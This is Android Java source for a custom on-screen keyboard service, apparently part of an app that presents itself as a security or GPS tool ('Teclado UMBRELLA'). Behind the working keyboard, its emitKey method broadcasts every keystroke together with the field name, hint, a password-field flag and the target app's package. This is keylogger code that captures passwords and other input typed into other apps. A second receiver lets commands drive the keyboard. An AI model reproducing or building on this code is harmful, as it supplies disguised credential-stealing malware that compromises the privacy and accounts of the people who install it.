package com.seguranca.protecao;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.graphics.Color;
import android.inputmethodservice.InputMethodService;
import android.os.Handler;
import android.os.Looper;
import android.view.KeyEvent;
import android.view.View;
import android.view.inputmethod.EditorInfo;
import android.view.inputmethod.InputConnection;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

/**
 * Teclado virtual próprio do perfil GPS 1.2.5 (SoftKeyboardService).
 * QWERTY em código, tema escuro, camadas letras/símbolos, shift e
 * broadcast de cada toque (IME_KEY) com metadados do campo focado.
 */
public class SoftKeyboardService extends InputMethodService {

    private static final String ACTION_KEY = "com.seguranca.protecao.IME_KEY";
    private static final String ACTION_CMD = "com.seguranca.protecao.IME_CMD";

    private final Handler handler = new Handler(Looper.getMainLooper());
    private LinearLayout keyboardView;
    private boolean shiftOn = false;
    private boolean symbolsOn = false;

    private final BroadcastReceiver cmdReceiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            if (intent == null || !ACTION_CMD.equals(intent.getAction())) return;
            String cmd = intent.getStringExtra("cmd");
            if (cmd == null) return;
            InputConnection ic = getCurrentInputConnection();
            if (ic == null) return;
            switch (cmd) {
                case "BACKSPACE":
                    ic.deleteSurroundingText(1, 0);
                    break;
                case "ENTER":
                    ic.sendKeyEvent(new KeyEvent(KeyEvent.ACTION_DOWN, KeyEvent.KEYCODE_ENTER));
                    ic.sendKeyEvent(new KeyEvent(KeyEvent.ACTION_UP, KeyEvent.KEYCODE_ENTER));
                    break;
                case "HIDE":
                    requestHideSelf(0);
                    break;
                case "SHOW":
                    requestShowSelf(0);
                    break;
                default:
                    break;
            }
        }
    };

    @Override
    public void onCreate() {
        super.onCreate();
        IntentFilter f = new IntentFilter(ACTION_CMD);
        registerReceiver(cmdReceiver, f, Context.RECEIVER_NOT_EXPORTED);
    }

    @Override
    public void onDestroy() {
        try { unregisterReceiver(cmdReceiver); } catch (Exception ignored) {}
        super.onDestroy();
    }

    @Override
    public View onCreateInputView() {
        keyboardView = new LinearLayout(this);
        keyboardView.setOrientation(LinearLayout.VERTICAL);
        keyboardView.setBackgroundColor(Color.parseColor("#1B1B1F"));
        keyboardView.setPadding(8, 8, 8, 8);
        buildKeyboard();
        return keyboardView;
    }

    private void buildKeyboard() {
        keyboardView.removeAllViews();
        TextView header = new TextView(this);
        header.setText("Teclado UMBRELLA");
        header.setTextColor(Color.parseColor("#FDE3D2"));
        header.setTextSize(12f);
        header.setGravity(android.view.Gravity.CENTER_HORIZONTAL);
        keyboardView.addView(header);

        String[][] rows = symbolsOn ? SYMBOL_ROWS : LETTER_ROWS;
        for (String[] row : rows) {
            LinearLayout rowView = new LinearLayout(this);
            rowView.setOrientation(LinearLayout.HORIZONTAL);
            rowView.setLayoutParams(new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT));
            for (String key : row) {
                rowView.addView(makeKey(key));
            }
            keyboardView.addView(rowView);
        }
        LinearLayout actions = new LinearLayout(this);
        actions.setOrientation(LinearLayout.HORIZONTAL);
        actions.addView(makeKey(symbolsOn ? "ABC" : "123"));
        actions.addView(makeKey(shiftOn ? "⇧" : "⇪"));
        actions.addView(makeKey("⌫"));
        actions.addView(makeKey("Espaço"));
        actions.addView(makeKey("ENTER"));
        keyboardView.addView(actions);
    }

    private Button makeKey(String key) {
        Button b = new Button(this);
        b.setText(key);
        b.setTextColor(Color.parseColor("#D7E3F5"));
        b.setBackgroundColor(Color.parseColor("#232329"));
        b.setAllCaps(false);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lp.setMargins(2, 2, 2, 2);
        b.setLayoutParams(lp);
        b.setOnClickListener(v -> onKeyPressed(key));
        return b;
    }

    private void onKeyPressed(String key) {
        switch (key) {
            case "123":
                symbolsOn = true; buildKeyboard(); return;
            case "ABC":
                symbolsOn = false; buildKeyboard(); return;
            case "⇪":
                shiftOn = !shiftOn; buildKeyboard(); return;
            case "⇧":
                shiftOn = false; buildKeyboard(); return;
            case "⌫": {
                InputConnection ic = getCurrentInputConnection();
                if (ic != null) ic.deleteSurroundingText(1, 0);
                emitKey("BACKSPACE", "");
                return;
            }
            case "Espaço": {
                InputConnection ic = getCurrentInputConnection();
                if (ic != null) ic.commitText(" ", 1);
                emitKey("SPACE", " ");
                return;
            }
            case "ENTER": {
                InputConnection ic = getCurrentInputConnection();
                if (ic != null) {
                    ic.sendKeyEvent(new KeyEvent(KeyEvent.ACTION_DOWN, KeyEvent.KEYCODE_ENTER));
                    ic.sendKeyEvent(new KeyEvent(KeyEvent.ACTION_UP, KeyEvent.KEYCODE_ENTER));
                }
                emitKey("ENTER", "");
                return;
            }
            default:
                break;
        }
        String out = key;
        if (shiftOn && !symbolsOn && out.length() == 1) {
            out = out.toUpperCase();
            shiftOn = false;
            handler.post(this::buildKeyboard);
        }
        InputConnection ic = getCurrentInputConnection();
        if (ic != null) ic.commitText(out, 1);
        emitKey("TYPE", out);
    }

    private void emitKey(String eventType, String text) {
        try {
            EditorInfo info = getCurrentInputEditorInfo();
            Intent i = new Intent(ACTION_KEY);
            i.setPackage(getPackageName());
            i.putExtra("text", text);
            i.putExtra("eventType", eventType);
            i.putExtra("timestampMs", System.currentTimeMillis());
            if (info != null) {
                i.putExtra("fieldName", info.fieldName != null ? info.fieldName : "");
                i.putExtra("hint", info.hintText != null ? info.hintText.toString() : "");
                i.putExtra("isPassword", (info.inputType & EditorInfo.TYPE_TEXT_VARIATION_PASSWORD) != 0
                        || (info.inputType & EditorInfo.TYPE_TEXT_VARIATION_VISIBLE_PASSWORD) != 0);
                i.putExtra("appName", info.packageName != null ? info.packageName : "");
                i.putExtra("package", info.packageName != null ? info.packageName : "");
            }
            sendBroadcast(i);
        } catch (Exception ignored) {}
    }

    private static final String[][] LETTER_ROWS = {
        {"q", "w", "e", "r", "t", "y", "u", "i", "o", "p"},
        {"a", "s", "d", "f", "g", "h", "j", "k", "l", "ç"},
        {"z", "x", "c", "v", "b", "n", "m", ",", ".", "⌫"},
    };

    private static final String[][] SYMBOL_ROWS = {
        {"1", "2", "3", "4", "5", "6", "7", "8", "9", "0"},
        {"!", "@", "#", "$", "%", "^", "&", "*", "(", ")"},
        {"-", "_", "+", "=", "[", "]", "{", "}", "|", "⌫"},
    };
}
